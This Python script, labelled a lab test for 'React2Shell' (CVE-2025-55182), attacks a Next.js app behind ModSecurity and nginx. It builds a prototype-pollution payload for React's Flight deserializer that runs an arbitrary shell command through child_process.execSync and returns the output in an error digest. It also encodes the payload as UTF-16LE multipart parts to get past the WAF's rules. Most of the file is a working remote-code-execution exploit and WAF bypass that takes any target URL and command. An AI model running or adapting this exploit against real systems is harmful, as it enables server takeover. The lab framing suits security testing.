#!/usr/bin/env python3
"""
React2Shell Lab — CVE-2025-55182 test script
Tests three scenarios against the ModSecurity + nginx + Next.js stack.

Usage:
  python3 test_lab.py [host] [cmd]
  python3 test_lab.py http://localhost whoami   # default
"""

import sys, json, uuid, re, warnings
import requests

warnings.filterwarnings("ignore")   # suppress InsecureRequestWarning for HTTPS

TARGET = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
CMD    = sys.argv[2] if len(sys.argv) > 2 else "whoami"

GREEN  = "\033[92m"
RED    = "\033[91m"
YELLOW = "\033[93m"
BLUE   = "\033[94m"
CYAN   = "\033[96m"
DIM    = "\033[2m"
RESET  = "\033[0m"

def label(color, tag, msg):
    print(f"{color}[{tag}]{RESET} {msg}")

def show_response(r, max_body=600):
    """Print status line, selected headers, and raw body excerpt."""
    print(f"  {DIM}HTTP {r.status_code}  {len(r.content)} bytes{RESET}")
    interesting = ["content-type", "x-powered-by", "server", "x-nextjs-cache"]
    for k, v in r.headers.items():
        if k.lower() in interesting:
            print(f"  {DIM}{k}: {v}{RESET}")
    body = r.text
    if body:
        excerpt = body[:max_body]
        print(f"  {DIM}Body:{RESET}")
        for line in excerpt.splitlines():
            print(f"    {DIM}{line}{RESET}")
        if len(body) > max_body:
            print(f"    {DIM}… ({len(body) - max_body} bytes truncated){RESET}")

# ── Flight protocol payload (two-field multipart) ─────────────────────────────
#
# CVE-2025-55182 fires inside React's Flight deserializer (decodeReply).
#
#   Field "0": prototype-pollution gadget
#     - "then": $1:__proto__:then  — poisons Object.prototype.then
#     - "_response._formData.get": $1:constructor:constructor  — Function ctor
#     - "_response._prefix": JS injected as the function body
#     - "value": '{"then": "$B0"}' — blocked chunk reference forces lazy eval
#   Field "1": "$@0" — lazy Flight reference back to chunk 0 (closes the loop)
#
# Output exfiltration: throw Object.assign(new Error('NEXT_REDIRECT'), {digest})
# Next.js catches it, serialises to Flight error chunk: 1:E{"digest":"<output>"}

def _flight_fields(cmd: str) -> dict:
    safe = cmd.replace("\\", "\\\\").replace("'", "\\'")
    prefix = (
        f"var res=process.mainModule.require('child_process')"
        f".execSync('{safe}',{{timeout:5000}}).toString().trim();"
        f"throw Object.assign(new Error('NEXT_REDIRECT'),{{digest:`${{res}}`}});"
    )
    field_0 = json.dumps({
        "then":   "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value":  '{"then": "$B0"}',
        "_response": {
            "_prefix":   prefix,
            "_formData": {"get": "$1:constructor:constructor"},
        },
    })
    return {"0": (None, field_0), "1": (None, '"$@0"')}

def _build_utf16le_body(fields: dict) -> tuple:
    """
    Per-part charset=UTF-16LE on the Content-Type header (not the outer multipart).
    Busboy decodes each part's bytes using its declared charset; the WAF sees raw
    UTF-16LE bytes that don't match ASCII __proto__/constructor patterns.
    """
    boundary = uuid.uuid4().hex
    parts = b""
    for name, (_, value) in fields.items():
        parts += (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{name}"\r\n'
            f"Content-Type: text/plain; charset=UTF-16LE\r\n\r\n"
        ).encode("ascii")
        parts += value.encode("utf-16-le")
        parts += b"\r\n"
    parts += f"--{boundary}--\r\n".encode("ascii")
    return parts, f"multipart/form-data; boundary={boundary}"

def _parse_digest(text: str) -> str | None:
    m = re.search(r'"digest"\s*:\s*"([^"]*)"', text)
    return m.group(1) if m else None

# ── Test 1: normal GET — should return 200 ───────────────────────────────────

def test_normal():
    label(BLUE, "TEST 1", "Normal GET / — expect 200")
    try:
        r = requests.get(f"{TARGET}/", verify=False, timeout=5)
        if r.status_code == 200:
            label(GREEN, "PASS", "HTTP 200 — WAF lets normal traffic through")
        else:
            label(RED, "FAIL", f"HTTP {r.status_code} — unexpected")
            show_response(r)
    except Exception as e:
        label(RED, "ERR", str(e))
    print()

# ── Test 2: raw UTF-8 payload — WAF should block ─────────────────────────────

def test_blocked():
    label(BLUE, "TEST 2", "Raw Flight payload (UTF-8) — expect 403")
    fields = _flight_fields(CMD)
    try:
        r = requests.post(
            f"{TARGET}/",
            files=fields,
            headers={"Next-Action": "x"},
            verify=False,
            timeout=5,
        )
        if r.status_code == 403:
            label(GREEN, "PASS", "HTTP 403 — WAF blocked __proto__ in UTF-8 body")
        else:
            label(RED, "FAIL", f"HTTP {r.status_code} — WAF did NOT block")
            show_response(r)
    except Exception as e:
        label(RED, "ERR", str(e))
    print()

# ── Test 3: UTF-16LE bypass — should bypass WAF and reach Next.js ────────────

def test_bypass():
    label(BLUE, "TEST 3", f"UTF-16LE bypass — command: {CMD!r}")
    fields  = _flight_fields(CMD)
    body, ct = _build_utf16le_body(fields)
    try:
        r = requests.post(
            f"{TARGET}/",
            data=body,
            headers={"Next-Action": "x", "Content-Type": ct},
            verify=False,
            timeout=10,
        )
        label(YELLOW, "STATUS", f"HTTP {r.status_code}")

        if r.status_code == 403:
            label(RED, "BLOCKED", "WAF caught UTF-16LE — rules 920270/922110 still active")
            show_response(r, max_body=300)
        else:
            # Always show raw body so you can see the Flight wire format
            show_response(r)
            digest = _parse_digest(r.text)
            if digest:
                print()
                label(GREEN, "RCE", f"Command output (via error digest): {CYAN}{digest!r}{RESET}")
                label(GREEN, "PASS", "Full chain: WAF bypass + RCE confirmed")
            else:
                label(YELLOW, "THROUGH", "Reached Next.js — no digest found, check raw body above")
    except Exception as e:
        label(RED, "ERR", str(e))
    print()


if __name__ == "__main__":
    print(f"\n{BLUE}React2Shell Lab — CVE-2025-55182{RESET}")
    print(f"Target  : {TARGET}")
    print(f"Command : {CMD!r}")
    print(f"Stack   : ModSecurity (CRS) → nginx → Next.js 16.0.6\n")
    test_normal()
    test_blocked()
    test_bypass()
